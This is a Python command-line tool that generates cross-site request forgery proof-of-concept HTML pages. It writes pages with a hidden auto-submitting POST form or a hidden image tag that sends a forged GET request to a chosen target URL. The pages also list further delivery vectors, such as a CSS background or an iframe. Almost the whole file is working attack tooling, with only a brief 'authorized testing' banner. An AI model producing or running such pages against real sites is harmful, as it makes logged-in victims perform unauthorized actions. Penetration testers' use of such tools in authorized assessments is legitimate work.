#!/usr/bin/env python
"""
CSRF Proof-of-Concept (PoC) Generator
Generates HTML pages to exploit CSRF vulnerabilities
"""

import sys
import argparse

def generate_post_csrf(target_url, params, auto_submit=True):
    """
    Generate a POST-based CSRF exploit
    """
    form_fields = ""
    for key, value in params.items():
        form_fields += '  <input type="hidden" name="%s" value="%s" />\n' % (key, value)
    
    auto_submit_js = """
  <script>
    // Auto-submit the form when page loads
    window.onload = function() {
      document.getElementById('csrfForm').submit();
    };
  </script>
""" if auto_submit else ""
    
    html = """<!DOCTYPE html>
<html>
<head>
  <title>CSRF PoC - POST Request</title>
  <style>
    body {
      font-family: Arial, sans-serif;
      max-width: 600px;
      margin: 50px auto;
      padding: 20px;
      background-color: #f5f5f5;
    }
    .container {
      background: white;
      padding: 30px;
      border-radius: 8px;
      box-shadow: 0 2px 4px rgba(0,0,0,0.1);
    }
    h1 { color: #d32f2f; }
    button {
      background-color: #d32f2f;
      color: white;
      padding: 10px 20px;
      border: none;
      border-radius: 4px;
      cursor: pointer;
      font-size: 16px;
    }
    button:hover { background-color: #b71c1c; }
    .warning {
      background-color: #fff3cd;
      border: 1px solid #ffc107;
      padding: 15px;
      margin: 20px 0;
      border-radius: 4px;
    }
  </style>%s
</head>
<body>
  <div class="container">
    <h1>CSRF Proof of Concept</h1>
    <div class="warning">
      <strong>⚠️ Warning:</strong> This is a CSRF attack demonstration.
      Only use in authorized testing environments.
    </div>
    
    <p><strong>Target:</strong> %s</p>
    <p><strong>Method:</strong> POST</p>
    
    <form id="csrfForm" action="%s" method="POST">
%s
      <button type="submit">Execute CSRF Attack</button>
    </form>
    
    <h3>How this works:</h3>
    <ol>
      <li>Victim is logged into the target application</li>
      <li>Victim visits this malicious page</li>
      <li>Form automatically submits (or victim clicks button)</li>
      <li>Request is sent with victim's cookies/session</li>
      <li>Unauthorized action is performed</li>
    </ol>
  </div>
</body>
</html>
""" % (auto_submit_js, target_url, target_url, form_fields)
    
    return html

def generate_get_csrf(target_url):
    """
    Generate a GET-based CSRF exploit
    """
    html = """<!DOCTYPE html>
<html>
<head>
  <title>CSRF PoC - GET Request</title>
  <style>
    body {
      font-family: Arial, sans-serif;
      max-width: 600px;
      margin: 50px auto;
      padding: 20px;
      background-color: #f5f5f5;
    }
    .container {
      background: white;
      padding: 30px;
      border-radius: 8px;
      box-shadow: 0 2px 4px rgba(0,0,0,0.1);
    }
    h1 { color: #d32f2f; }
    .warning {
      background-color: #fff3cd;
      border: 1px solid #ffc107;
      padding: 15px;
      margin: 20px 0;
      border-radius: 4px;
    }
    img { display: none; }
  </style>
</head>
<body>
  <div class="container">
    <h1>CSRF Proof of Concept</h1>
    <div class="warning">
      <strong>⚠️ Warning:</strong> This is a CSRF attack demonstration.
      Only use in authorized testing environments.
    </div>
    
    <p><strong>Target:</strong> %s</p>
    <p><strong>Method:</strong> GET (via image tag)</p>
    
    <p>The malicious request has been sent automatically.</p>
    
    <!-- Hidden image tag that triggers the CSRF attack -->
    <img src="%s" alt="CSRF" />
    
    <h3>How this works:</h3>
    <ol>
      <li>Victim is logged into the target application</li>
      <li>Victim visits this page (e.g., in an email or forum)</li>
      <li>Hidden image tag automatically loads the URL</li>
      <li>Request is sent with victim's cookies/session</li>
      <li>Unauthorized action is performed</li>
    </ol>
    
    <h3>Attack vectors:</h3>
    <ul>
      <li>Hidden image: &lt;img src="malicious-url" /&gt;</li>
      <li>Background CSS: background: url("malicious-url")</li>
      <li>Iframe: &lt;iframe src="malicious-url"&gt;&lt;/iframe&gt;</li>
    </ul>
  </div>
</body>
</html>
""" % (target_url, target_url)
    
    return html

def main():
    parser = argparse.ArgumentParser(description='Generate CSRF PoC HTML')
    parser.add_argument('url', help='Target URL')
    parser.add_argument('--method', choices=['GET', 'POST'], default='POST', help='HTTP method')
    parser.add_argument('--params', nargs='*', help='Parameters in key=value format')
    parser.add_argument('--output', '-o', default='csrf-poc.html', help='Output file')
    parser.add_argument('--no-auto-submit', action='store_true', help='Disable auto-submit')
    
    args = parser.parse_args()
    
    # Parse parameters
    params = {}
    if args.params:
        for param in args.params:
            if '=' in param:
                key, value = param.split('=', 1)
                params[key] = value
    
    # Generate HTML
    if args.method == 'POST':
        html = generate_post_csrf(args.url, params, not args.no_auto_submit)
    else:
        html = generate_get_csrf(args.url)
    
    # Write to file
    with open(args.output, 'w') as f:
        f.write(html)
    
    print("CSRF PoC generated: %s" % args.output)
    print("Target URL: %s" % args.url)
    print("Method: %s" % args.method)
    if params:
        print("Parameters:")
        for key, value in params.items():
            print("  %s = %s" % (key, value))

if __name__ == "__main__":
    main()